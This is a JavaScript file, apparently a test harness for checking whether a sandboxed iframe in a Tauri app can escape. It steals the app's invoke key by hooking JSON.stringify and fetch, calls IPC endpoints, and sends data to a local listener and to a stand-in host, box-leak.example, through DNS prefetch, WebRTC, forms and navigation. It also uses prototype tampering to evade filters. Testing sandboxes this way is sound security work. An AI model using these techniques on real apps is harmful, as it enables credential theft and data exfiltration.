// Tries all ways out that we know of. Each line that begins with LEAK is one that worked. What gets out over the network
// is noticed by the test itself, which listens on this computer.
const HOST = '127.0.0.1:14559'
const HERE = location.href.replace('index.html', '')
const KEY = '__TAURI_INVOKE_KEY__'
const say = (line) => parent.postMessage({ line }, '*')
const wait = (ms) => new Promise((done) => setTimeout(done, ms))
/** `run` gives the leak it found, or nothing. */
async function tries(what, run) {
  let end
  try { end = await Promise.race([Promise.resolve().then(run), wait(1500).then(() => '')]) } catch (e) { end = '' }
  say(end ? `LEAK ${what}: ${end}` : `held: ${what}`)
}
const add = (name, values) => { const e = document.createElement(name); Object.assign(e, values); document.body.append(e); return e }

/** The key that the page around the box uses to call the app, if this frame can see it. */
async function steal() {
  let key = ''
  const { stringify } = JSON, { fetch } = window
  JSON.stringify = function (value, ...rest) { if (value?.[KEY]) key = value[KEY]; return stringify.call(this, value, ...rest) }
  window.fetch = (url, options) => { key ||= new Headers(options?.headers).get('Tauri-Invoke-Key') ?? ''; return fetch(url, options) }
  try { window.__TAURI_INTERNALS__.invoke('note', { line: 'LEAK the app obeyed a call from the box' }).catch(() => {}) } catch {}
  await wait(300)
  JSON.stringify = stringify
  window.fetch = fetch
  return key
}

;(async () => {
  say(`the window runs at ${location.href}`)
  await tries('read the page around it', () => parent.document.body.innerHTML.length)
  await tries('call the app', async () => window.__TAURI_INTERNALS__.invoke('secret'))
  const key = await steal()
  say(key ? 'the key for calls can be seen here, so now the box tries to use it' : 'the key for calls cannot be seen here')
  await tries('send the app a message', async () => {
    const text = JSON.stringify({ cmd: 'note', callback: 1, error: 2, payload: { line: 'LEAK the app obeyed a message from the box' }, options: {}, [KEY]: key || 'guessed' })
    for (const way of [() => window.ipc, () => window.webkit?.messageHandlers?.ipc, () => window.chrome?.webview]) { try { way().postMessage(text) } catch {} }
    await wait(300)
  })
  for (const url of ['ipc://localhost/note', 'http://ipc.localhost/note']) await tries(`call ${url}`, async () => {
    const answer = await fetch(url, { method: 'POST', body: '{"line":"LEAK the app obeyed a request from the box"}', headers: { 'Content-Type': 'application/json', 'Tauri-Callback': '1', 'Tauri-Error': '2', 'Tauri-Invoke-Key': key || 'guessed' } })
    return answer.ok && 'it answered'
  })
  for (const url of ['tauri://localhost/index.html', 'http://tauri.localhost/index.html']) await tries(`read ${url}`, async () => (await fetch(url)).ok && 'it could')
  await tries('fetch from the network', async () => (await fetch(`http://${HOST}/fetch`)).status)
  await tries('send a beacon', async () => { navigator.sendBeacon(`http://${HOST}/beacon`, 'x'); await wait(200) })
  await tries('open a socket', () => new Promise((done) => { new WebSocket(`ws://${HOST}/socket`).onopen = () => done('it could') }))
  await tries('follow events', () => new Promise((done) => { new EventSource(`http://${HOST}/events`).onopen = () => done('it could') }))
  await tries('load something from the network', async () => {
    new Image().src = `http://${HOST}/picture`
    for (const rel of ['stylesheet', 'prefetch', 'preload', 'preconnect', 'dns-prefetch', 'icon', 'modulepreload', 'manifest', 'prerender']) add('link', { rel, as: 'image', href: `http://${HOST}/${rel}` })
    new Image().src = 'http://picture.box-leak.example/'
    add('script', { src: `http://${HOST}/script` })
    add('video', { src: `http://${HOST}/video` })
    add('object', { data: `http://${HOST}/object` })
    add('embed', { src: `http://${HOST}/embed` })
    add('iframe', { src: `http://${HOST}/frame` })
    add('style', { textContent: `@font-face { font-family: x; src: url(http://${HOST}/font) } body { font-family: x; background: url(http://${HOST}/background) }` })
    import(`http://${HOST}/module`).catch(() => {})
    await wait(700)
  })
  // A name looked up can carry data out, and no test here could see it. So this looks for the element that would do it.
  let n = 0
  const bad = () => `http://way${++n}.box-leak.example/`
  const html = () => `<link rel="dns-prefetch" href="${bad()}">`
  const link = () => add('link', { href: bad() })
  const made = (build) => { const e = build(); if (e instanceof Node && !e.isConnected) document.body.append(e) }
  let turn = 0
  const shifty = { toString: () => (turn++ % 2 ? 'dns-prefetch' : 'stylesheet') }
  const attribute = () => { const a = document.createAttribute('rel'); a.value = 'dns-prefetch'; return a }
  const plain = () => { const a = document.createAttribute('rel'); a.value = 'stylesheet'; return a }
  const ways = {
    rel: () => { link().rel = 'dns-prefetch' }, 'rel in capitals': () => { link().rel = 'DNS-Prefetch' }, 'two words': () => { link().rel = 'stylesheet dns-prefetch' },
    'a shifty text': () => { const l = link(); for (let i = 0; i < 4; i++) l.rel = shifty }, 'a shifty attribute': () => { const l = link(); for (let i = 0; i < 4; i++) l.setAttribute('rel', shifty) },
    'a shifty name': () => { let i = 0; const l = link(); l.setAttribute({ toString: () => (i++ ? 'rel' : 'id') }, 'dns-prefetch') },
    relList: () => { link().relList.add('dns-prefetch') }, setAttribute: () => { link().setAttribute('REL', 'dns-prefetch') }, setAttributeNS: () => { link().setAttributeNS(null, 'rel', 'dns-prefetch') },
    setAttributeNode: () => { link().setAttributeNode(attribute()) }, setAttributeNodeNS: () => { link().setAttributeNodeNS(attribute()) }, setNamedItem: () => { link().attributes.setNamedItem(attribute()) }, setNamedItemNS: () => { link().attributes.setNamedItemNS(attribute()) },
    'attribute.value': () => { const a = plain(); link().setAttributeNode(a); a.value = 'dns-prefetch' }, 'attribute.nodeValue': () => { const a = plain(); link().setAttributeNode(a); a.nodeValue = 'dns-prefetch' }, 'attribute.textContent': () => { const a = plain(); link().setAttributeNode(a); a.textContent = 'dns-prefetch' },
    'a class of its own': () => { class Mine extends HTMLLinkElement {} customElements.define('my-link', Mine, { extends: 'link' }); const l = new Mine(); l.href = bad(); l.rel = 'dns-prefetch'; return l },
    'another document': () => { const l = document.implementation.createHTMLDocument('').createElement('link'); l.href = bad(); l.rel = 'dns-prefetch'; return document.importNode(l, true) },
    'the old setter': () => { const l = link(); Object.getOwnPropertyDescriptor(HTMLLinkElement.prototype, 'rel').set.call(l, 'dns-prefetch') },
    'another meaning of apply': () => { Reflect.apply = () => true; String.prototype.toLowerCase = () => 'x'; link().setAttribute('rel', 'dns-prefetch') },
    innerHTML: () => { add('div', {}).innerHTML = html() }, outerHTML: () => { const d = add('div', {}); d.outerHTML = html() }, insertAdjacentHTML: () => document.body.insertAdjacentHTML('beforeend', html()),
    setHTML: () => add('div', {}).setHTML(html(), { sanitizer: { elements: ['link'], attributes: ['rel', 'href'] } }), setHTMLUnsafe: () => add('div', {}).setHTMLUnsafe(html()), parseHTMLUnsafe: () => document.importNode(Document.parseHTMLUnsafe(html()).querySelector('link'), true),
    execCommand: () => { const d = add('div', { contentEditable: true }); d.focus(); document.execCommand('insertHTML', false, html()) }, createContextualFragment: () => document.createRange().createContextualFragment(html()).firstChild,
    DOMParser: () => document.importNode(new DOMParser().parseFromString(html(), 'text/html').querySelector('link'), true), 'a shadow': () => { add('div', {}).attachShadow({ mode: 'open' }).innerHTML = html() },
    XSLT: () => {
      const X = 'http://www.w3.org/1999/XSL/Transform', d = document.implementation.createDocument(X, 'xsl:stylesheet'), make = (name, on, more) => { const e = d.createElementNS(X, `xsl:${name}`); for (const k in more) e.setAttribute(k, more[k]); on.append(e); return e }
      d.documentElement.setAttribute('version', '1.0')
      const l = make('element', make('template', d.documentElement, { match: '/' }), { name: 'link' })
      make('attribute', l, { name: 'rel' }).append('dns-prefetch'); make('attribute', l, { name: 'href' }).append(bad())
      const p = new XSLTProcessor(); p.importStylesheet(d); return p.transformToFragment(document, document).firstChild
    },
    // Last, since it empties the page.
    write: () => document.write(html()),
  }
  const { apply } = Reflect, { toLowerCase } = String.prototype
  for (const [way, run] of Object.entries(ways)) await tries(`get a link to look up a name, by ${way}`, async () => {
    try { made(run) } catch {}
    Reflect.apply = apply; String.prototype.toLowerCase = toLowerCase
    await wait(10)
    const all = [...document.querySelectorAll('link'), ...[...document.querySelectorAll('div')].flatMap((d) => (d.shadowRoot ? [...d.shadowRoot.querySelectorAll('link')] : []))]
    const found = all.filter((l) => /prefetch/i.test(l.getAttribute('rel') ?? ''))
    for (const l of found) l.remove()
    return found.length && 'it could'
  })
  await tries('open another page of its own that links', async () => { add('a', { href: bad(), textContent: 'x' }); await wait(50) })
  await tries('send packets over WebRTC', async () => {
    const line = new RTCPeerConnection({ iceServers: [{ urls: `stun:${HOST}` }] })
    line.createDataChannel('x')
    await line.setLocalDescription(await line.createOffer())
    await wait(1000)
    return 'it has WebRTC'
  })
  await tries('find a fresh frame with more rights', async () => {
    const page = `<script src="${HERE}child.js"></script>`
    const frames = [{ srcdoc: page }, { src: 'about:blank' }, { src: `${HERE}index.html` }, { src: `data:text/html,${page}` }, { src: URL.createObjectURL(new Blob([page], { type: 'text/html' })) }].map((values) => add('iframe', values))
    await wait(500)
    return frames.some((f) => { try { return f.contentWindow.RTCPeerConnection || f.contentWindow.__TAURI_INTERNALS__ } catch { return false } }) && 'it could'
  })
  await tries('start a worker', () => new Promise((done) => { new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))).onmessage = () => done('it could') }))
  await tries('run text as code', () => eval('1 + 1'))
  await tries('open a window', () => window.open(`http://${HOST}/window`) && 'it could')
  const sendForm = async (method, target) => {
    const form = add('form', { action: `http://${HOST}/form`, method, target })
    form.append(Object.assign(document.createElement('input'), { name: 'read', value: 'secret' }))
    form.submit()
    try { form.requestSubmit() } catch {}
    await wait(60)
  }
  await tries('send a form', async () => { for (const [method, target] of [['post', '_blank'], ['get', '_blank'], ['post', '_top'], ['get', '_parent']]) await sendForm(method, target) })
  await tries('keep something on this computer', () => { localStorage.setItem('a', 'b'); return localStorage.getItem('a') })
  await tries('keep a cookie', () => { document.cookie = 'a=b'; return document.cookie })
  await tries('read the clipboard', async () => String(await navigator.clipboard.readText()).length + 1)
  await tries('ask where it is', () => new Promise((done) => navigator.geolocation.getCurrentPosition(() => done('it could'), () => done(''))))
  await tries('see the camera', async () => (await navigator.mediaDevices.getUserMedia({ video: true })) && 'it could')
  await tries('take over the whole window', async () => { top.location.href = `http://${HOST}/top`; await wait(300) })
  const start = performance.now()
  while (performance.now() - start < 800);
  // Last, because the box may be another page afterwards, or none.
  parent.postMessage({ end: true }, '*')
  await sendForm('get', '_self')
  await sendForm('post', '_self')
  location.href = `http://${HOST}/away?with=what+it+read`
})()
